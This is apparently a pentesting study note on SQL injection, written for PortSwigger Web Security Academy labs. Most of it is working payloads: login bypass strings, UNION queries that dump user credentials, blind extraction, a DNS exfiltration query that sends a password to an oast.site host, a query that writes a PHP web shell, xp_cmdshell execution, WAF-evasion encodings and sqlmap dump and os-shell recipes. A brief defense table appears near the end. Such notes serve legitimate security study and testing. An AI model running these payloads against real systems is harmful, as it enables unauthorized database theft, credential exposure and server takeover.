# 💉 SQL Injection (SQLi)
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** User input is placed into a SQL query without parameterization — the app lets you change the *structure* of the query, not just its data.
>
> **FLOW:** DETECT (`'`) → IDENTIFY TYPE (error / union / blind / time) → DETERMINE DBMS → ENUMERATE SCHEMA → EXTRACT / ESCALATE
>
> **PRIMARY CHECKS:** `'` · `"` · `' OR 1=1-- -` · `' ORDER BY n-- -` · `' UNION SELECT NULL-- -` · time-delay payloads
>
> **GOAL:** Bypass auth, read the whole database, read/write server files, or reach RCE.

---

## 🎯 OBJECTIVE

Take control of the backend query. The art of SQLi isn't the single `' OR 1=1`, it's reading how the app reacts to a broken query and methodically escalating: prove injection → work out *where* the output surfaces → map the schema → pull the data (or chain to the filesystem / OS). When the page shows nothing back, you shift to **blind** techniques and let the app's *behaviour* or *timing* leak the data one bit at a time.

---

# 🔎 01 — DETECTION

> [!CHECK]
> Inject into **every** parameter, including headers (`User-Agent`, `Referer`, `X-Forwarded-For`), JSON fields, and cookies. Watch for three signals:
> - **Error** → `You have an error in your SQL syntax` (error-based goldmine)
> - **Behaviour change** → page differs on `' AND 1=1-- -` vs `' AND 1=2-- -` (boolean blind)
> - **Delay** → page hangs on a `SLEEP`/`WAITFOR` payload (time blind)

```sql
'            "            `
')           ")
'-- -        '#           '/*
' OR 1=1-- -
```

> [!TIP]
> In Burp, send the request to **Repeater**, add a quote, and compare responses. Then let **sqlmap** confirm boundaries: `sqlmap -r req.txt --batch --level=5 --risk=3`.

---

# 🧭 02 — DECISION TREE

```text
                INJECT  '  INTO A PARAMETER
                          │
                          ▼
                 How does the app react?
      ┌───────────────┬───────────────┬───────────────┐
      ▼               ▼               ▼               ▼
  SQL error       content changes   identical but   time delay
  shown           on 1=1 vs 1=2     results render   on SLEEP()
      │               │               │               │
      ▼               ▼               ▼               ▼
  ERROR-BASED     BOOLEAN BLIND     UNION-BASED     TIME-BASED BLIND
      └───────────────┴───────┬───────┴───────────────┘
                              ▼
                 Fingerprint DBMS → enumerate → extract
```

---

# 💥 03 — EXPLOITATION

## Vector 1 — Authentication Bypass
> [!WHEN]
> Input lands in a `WHERE user='...' AND pass='...'` login clause.
```sql
admin'-- -
admin' OR 1=1-- -
' OR 1=1 LIMIT 1-- -
admin')-- -          -- when the query wraps input in ( )
```

## Vector 2 — UNION-Based Extraction
> [!WHEN]
> Query results are rendered on the page. `UNION` welds your own SELECT onto the original.
```sql
-- 1) Count columns (increment until error)
' ORDER BY 1-- -      ' ORDER BY 2-- -   ...   ' ORDER BY N+1-- -  (error)
-- or
' UNION SELECT NULL-- -            ' UNION SELECT NULL,NULL-- -
-- 2) Find which columns are visible (must match count & be text-compatible)
' UNION SELECT 'a',NULL,NULL-- -
-- 3) Fingerprint + loot
' UNION SELECT @@version, database(), user()-- -          -- MySQL/MSSQL
' UNION SELECT version(), current_database(), NULL-- -    -- PostgreSQL
' UNION SELECT table_name,NULL FROM information_schema.tables-- -
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT username,password FROM users-- -
```

## Vector 3 — Blind (Boolean)
> [!WHEN]
> No output, no error — but the page *changes* for true vs false.
```sql
' AND 1=1-- -        (page normal → TRUE)
' AND 1=2-- -        (page differs → FALSE)
-- extract one char at a time
' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='s'-- -
```

## Vector 4 — Blind (Time)
> [!WHEN]
> No output and no visible difference — fall back to timing.
```sql
-- MySQL
' AND IF(1=1,SLEEP(5),0)-- -
-- PostgreSQL
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END-- -
-- MSSQL
'; IF (1=1) WAITFOR DELAY '0:0:5'-- -
-- Oracle
' AND 1=(SELECT CASE WHEN (1=1) THEN dbms_pipe.receive_message('a',5) ELSE 1 END FROM dual)-- -
```

## Vector 5 — Out-of-Band (OAST)
> [!WHEN]
> Fully blind, no timing channel — exfiltrate via DNS to a Burp Collaborator host.
```sql
-- MSSQL example
'; exec master..xp_dirtree '//'+(SELECT TOP 1 password FROM users)+'.oast.site/a'-- -
```

## Vector 6 — File / RCE (high privilege)
```sql
-- MySQL read / write (needs FILE priv, secure_file_priv empty)
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL-- -
' UNION SELECT '<?php system($_GET["c"]);?>',NULL INTO OUTFILE '/var/www/html/s.php'-- -
-- MSSQL command exec
'; EXEC xp_cmdshell 'whoami'-- -
```

---

# 🧪 04 — VERIFICATION

> [!SUCCESS]
> You retrieve the DBMS version, dump real credentials, or a time payload reliably delays the response by exactly your chosen seconds. For blind, confirm the same char twice before trusting it.

```bash
# Automate the grind once you've proven it manually
sqlmap -r req.txt --batch --dbms=mysql --technique=BT --dump -T users
```

---

# 🛡️ 05 — DEFENSE

| Weakness | Fix |
|---|---|
| String-concatenated queries | **Parameterized queries / prepared statements** — the only complete fix |
| Verbose DB errors in responses | Generic error pages; log details server-side |
| Over-privileged DB user | Least privilege; revoke `FILE`, disable `xp_cmdshell` |
| WAF-only "protection" | Defence in depth — WAFs are bypassable (`/**/`, case, encoding) |

---

# ⚡ 06 — QUICK REFERENCE

| Goal | Payload |
|---|---|
| Detect | `'` → error/behaviour change |
| Auth bypass | `admin'-- -` · `' OR 1=1-- -` |
| Column count | `' ORDER BY N-- -` |
| Visible cols | `' UNION SELECT NULL,NULL-- -` |
| MySQL version | `' UNION SELECT @@version,NULL-- -` |
| List tables | `... FROM information_schema.tables` |
| Boolean blind | `' AND 1=1-- -` / `' AND 1=2-- -` |
| Time (MySQL) | `' AND SLEEP(5)-- -` |
| sqlmap | `sqlmap -r req.txt --batch --dump` |

---

# 🧠 07 — MUST REMEMBER

> [!ABSTRACT]
> **Comment syntax and context are everything.** MySQL `--` needs a trailing space (`-- -`); watch for parentheses and quotes already wrapping your input and close them first. If results render → **UNION**. If only behaviour changes → **boolean blind**. If nothing changes → **time/OAST blind**. Prove it by hand, then let `sqlmap` do the character-by-character grind.

> [!FAILURE]
> Nothing happening usually means: prepared statements, input cast to int, a WAF, or no SQL backend at all. Re-check the injection context before assuming it's not vulnerable.

---

# 🧰 OPERATOR ARSENAL

### WAF / filter bypass
```sql
/*!50000UNION*/ /*!50000SELECT*/        -- MySQL inline-comment versioning
UNION/**/SELECT      UN/**/ION          -- comment / split keywords
%55NION %53ELECT                        -- URL-encode first letter
'+UNION+SELECT+'                        -- + for spaces
0x61646d696e                            -- hex-encode strings ('admin')
CONCAT(0x3a,version())                  -- avoid quotes
'/**/OR/**/1=1-- -                      -- comment spacers
```
### Column/version one-liners by DBMS
```sql
-- MySQL   : @@version  | database() | group_concat(schema_name)
-- MSSQL   : @@VERSION  | DB_NAME()  | string_agg(name,',')
-- Postgres: version()  | current_database() | string_agg(table_name,',')
-- Oracle  : SELECT banner FROM v$version | FROM dual (needs FROM!)
```
### sqlmap recipes (run after manual proof)
```bash
sqlmap -r req.txt --batch --dbs                       # list databases
sqlmap -r req.txt --batch -D app --tables
sqlmap -r req.txt --batch -D app -T users --dump
sqlmap -r req.txt --batch --level=5 --risk=3 --tamper=space2comment,between
sqlmap -r req.txt --batch --os-shell                  # if stacked/FILE priv
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Tested every param, JSON field, cookie, and header (`User-Agent`, `Referer`, `X-Forwarded-For`)
> - [ ] Identified injection type (error / union / boolean / time / OOB)
> - [ ] Fingerprinted DBMS before DBMS-specific payloads
> - [ ] Closed the right context (quotes / parens) and used correct comment style
> - [ ] Pulled schema → creds; tried `FILE`/stacked for file read-write / RCE
> - [ ] Captured proof (version string + dumped row) with timestamp

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
